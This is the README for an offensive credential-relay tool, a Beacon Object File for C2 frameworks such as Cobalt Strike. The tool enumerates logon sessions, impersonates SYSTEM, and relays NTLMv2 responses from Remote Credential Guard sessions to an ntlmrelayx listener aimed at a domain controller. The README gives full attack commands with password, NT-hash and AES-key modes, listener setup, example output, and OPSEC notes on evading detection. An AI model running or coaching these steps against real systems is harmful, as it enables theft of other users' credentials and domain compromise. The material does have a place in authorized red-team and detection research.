# RCG-Relay

![RCG-Relay banner](.github/rcg-relay.png)

NTLM relay through Remote Credential Guard (RCG) via TSSSP/RDPEAR - as a standalone Beacon Object File.

Enumerates domain logon sessions that match a broad heuristic, then attempts to relay NTLMv2 authentication from selected sessions to an `ntlmrelayx` listener. Enumeration does not establish that RCG is active.

## Build

```
make
```

Produces `build/rcg_relay.x64.o` and `build/rcg_relay.x86.o`.
The per-source object files are removed after linking, so a fresh `make` leaves only two BOFs.

**Requirements:** `make` and the mingw-w64 cross toolchain for both architectures: `x86_64-w64-mingw32-gcc`, `x86_64-w64-mingw32-ld`, `i686-w64-mingw32-gcc`, and `i686-w64-mingw32-ld`. Run `make` from the project root.

Run `make test` with a native C compiler to check NTLM Type 3 Unicode encoding and argument compatibility. The test executables are removed when the tests finish.

## Usage

Single string argument, space-separated. No packer script required.
Arguments containing spaces, including passwords and paths, are not supported by the current parser.
Load the x64 or x86 object that matches the architecture of the process running the BOF, and pass the command text below as its argument string. The exact BOF launch command depends on the C2 framework.

### Enumerate possible sessions

```
rcg_relay.x64.o enum
rcg_relay.x64.o enum verbose
```

Lists all logon sessions with LUID, logon type, domain\user, auth package, and a `Match` flag for sessions that pass a broad domain-user heuristic. A match does not confirm RCG or prove that a token can be opened. The `verbose` option adds WTS session state.

### Relay a specific LUID

```
rcg_relay <domain> <account> <password> relay:<host>:<port>[/path] luid:<hex>
```

### Try all matching sessions

```
rcg_relay <domain> <account> <password> relay:<host>:<port>[/path] all
```

Iterates process tokens whose LSA logon sessions match the domain-user heuristic. It tries each matching LUID until a Type 3 exchange completes, then moves to the next LUID. A completed HTTP exchange does not prove that the downstream target accepted the relay; check the listener output. Sessions without an accessible process token cannot be tried.

### Credential modes

**Password:**
```
rcg_relay corp.local svc Password123 relay:10.0.0.5:8080 luid:0x276cb6
```

**NT hash:**
```
rcg_relay corp.local svc hash:aabbccdd00112233aabbccdd00112233 relay:10.0.0.5:8080 luid:0x276cb6
```

**AES256:**
```
rcg_relay corp.local svc aes256:aabbccdd00112233aabbccdd00112233aabbccdd00112233aabbccdd00112233 relay:10.0.0.5:8080 luid:0x276cb6
```

### Options

| Keyword | Description |
|---------|-------------|
| `relay:<host>:<port>[/path]` | **Required.** ntlmrelayx HTTP listener endpoint. Path defaults to `/` if omitted. |
| `luid:<hex>` | Target a specific logon session by LUID |
| `all` | Try each matching session with an accessible process token |
| `hash:<32hex>` | Use NT hash instead of password |
| `aes256:<64hex>` | Use AES256 key instead of password |
| `spn:<SPN>` | Override the auto-generated SPN |

Either `luid:<hex>` or `all` is required for relay mode.
The two selectors cannot be combined. Duplicate options, extra arguments, and relay hosts or paths longer than 255 characters are rejected.

## How it works

1. **Enum mode** calls `LsaEnumerateLogonSessions` / `LsaGetLogonSessionData` to list sessions, marking broad domain-user matches based on account and logon-domain information. It cannot identify active RCG sessions by itself.

2. **Relay mode** impersonates SYSTEM, finds a process token matching the target LUID or SID, then:
   - Runs a TSSSP/CredSSP handshake using the machine account's Kerberos key, with a limit of eight rounds
   - Connects to the ntlmrelayx HTTP listener, sends an NTLM Negotiate (Type 1)
   - Receives the NTLM Challenge (Type 2) from ntlmrelayx
   - Passes the challenge into the TSSSP/RDPEAR channel, which asks CredGuard's LSA isolation for the RCG-protected user's NTLMv2 response
   - Builds the NTLM Authenticate (Type 3) and sends it back to ntlmrelayx for relay to the target service

## Prerequisites

- **Ability to impersonate SYSTEM** on the test host
- A **machine account** with a known password, NT hash, or AES256 key
- A **DNS A record** for the machine account hostname pointing to a **non-local IP** for environments where the TSSSP loopback check applies
- **ntlmrelayx.py** (or similar) running with an HTTP listener
- **Remote Credential Guard** must be enabled on the target, with active RCG sessions present

### Machine account setup

The TSSSP handshake requires a Kerberos service ticket for a valid SPN. The BOF auto-generates the SPN from the machine account name (e.g., account `svc$` in domain `corp.local` produces `HOST/svc.corp.local`). For this to work:

1. Create a machine account (or use an existing one with a known key)
2. Add a DNS A record for `svc.corp.local` pointing to any IP that is **not** the compromised host
3. Confirm that the SPN `HOST/svc.corp.local` is registered for the account

In tested environments, a local SPN resolution causes the TSSSP client to reject the handshake. A missing SPN may cause an NTLM fallback and an early handshake failure.

## Attacker setup

```bash
# Start ntlmrelayx targeting LDAP on the DC
ntlmrelayx.py -t ldaps://dc01.corp.local --http-port 8080 --no-multirelay
```

From your C2:
```
# Step 1: Find possible sessions
rcg_relay enum

# Step 2: Relay the target LUID
rcg_relay corp.local svc Password123 relay:10.0.0.5:8080 luid:0x276cb6
```

## Example output

**Enumeration:**
```
[*] 3 logon session(s)

LUID               Type           Domain\User                      AuthPkg      Sess Match
0x690e81           RDP            CORP\administrator               Kerberos     2    yes
0x3e7              Service        NT AUTHORITY\SYSTEM              Negotiate    0
0x3e4              Service        NT AUTHORITY\NETWORK SERVICE     Negotiate    0

[*] 1 domain session(s) matched; RCG activity is unverified
```

**Relay:**

The round count below is from one example run. It can vary, and the
implementation stops after at most eight rounds.

```
[*] rcg_relay: domain=corp.local account=svc$ spn=HOST/svc.corp.local
[*] Relay target: 10.0.0.5:8080/
[*] Target LUID: 0x690e81
[*] Impersonating SYSTEM
[*] Trying PID 400 (someprocess.exe)
[*] TSSSP credentials acquired
[*] TSSSP handshake complete (4 rounds)
[*] Connecting to relay listener 10.0.0.5:8080/
[*] NTLM Type 3 exchange completed (HTTP 404); check ntlmrelayx for the relay result
[*] Type 3 submitted for 1 session(s); verify results in ntlmrelayx
[*] Relay attempts completed; check listener output
```

## Limitations

- **NTLM relay only** - this tool extracts NTLMv2 responses, not Kerberos TGTs or session keys. You need a relay target that accepts NTLM authentication.
- **Credential Guard and direct extraction** - Credential Guard can prevent direct extraction of NT hashes from LSA. This tool attempts a TSSSP/RDPEAR relay instead; success depends on the host configuration.
- **SMB relay to DCs** - SMB signing policy can prevent useful relay to a domain controller. Check the target's policy and the listener result.
- **Session reuse** - a successful relay may consume the usable credential state for that session. A fresh RDP login may be needed before another attempt.
- **SPN resolution** - a target SPN resolving to the local machine may trigger TSSSP loopback rejection. Verify resolution in the test environment.
- **Requires active RCG sessions** - if no users are logged in with Remote Credential Guard, there is nothing to relay.
- **Relay result confirmation** - the HTTP response from ntlmrelayx does not always reveal whether the target accepted authentication. With `--no-multirelay`, ntlmrelayx can return HTTP 404 after either success or failure. Check its output for the actual result.
- **HTTP listener framing** - the initial NTLM challenge response may have a bounded `Content-Length` body. Chunked or otherwise unsupported body framing is rejected before Type 3 is sent.

## OPSEC considerations

- **Network traffic** - the handshake may generate Kerberos traffic to a domain controller; relay mode also connects to the HTTP listener. Actual traffic depends on ticket caching and the environment.
- **Event logs** - session enumeration, token impersonation, and Kerberos activity may generate audit records, depending on host policy and whether a request reaches the domain controller.
- **Process token enumeration** - the `all` mode opens every process on the system to check tokens. This is noisy. Prefer `luid:<hex>` to target a specific session.
- **Memory footprint** - the BOF runs in the host process; the object size varies by build.
- **Detection surface** - TSSSP/RDPEAR abuse is a known technique. EDR products may flag the CredSSP handshake pattern, the use of `CREDSSP_FLAG_REDIRECT`, or the AS-REQ for a machine account SPN from a process that wouldn't normally make one.

## Supported C2 frameworks

Any C2 that supports BOF execution with raw string arguments:

- Cobalt Strike (`inline-execute`)
- AdaptixC2 (`execute bof`)
- Havoc
- Sliver (via BOF extension)
- Other COFF loaders

The BOF auto-detects both packed binary arguments and raw string arguments, so it works with or without a packer script. It also recognizes the exact three-byte form produced when AdaptixC2 Base64-decodes the bare `enum` command.

## Credits

- Based on the Kerberos/TSSSP engine from [DumpGuard-BOF](https://github.com/rtj-dev/dumpguard-bof) by rtj-dev
- TSSSP/RDPEAR credential extraction technique documented by [Gabriel Landau](https://twitter.com/GabrielLandworx) and others
- Remote Credential Guard internals based on research by the security community around CredSSP and RDP restricted admin mode

## Intended use

This project is provided for authorized security testing and educational purposes only.
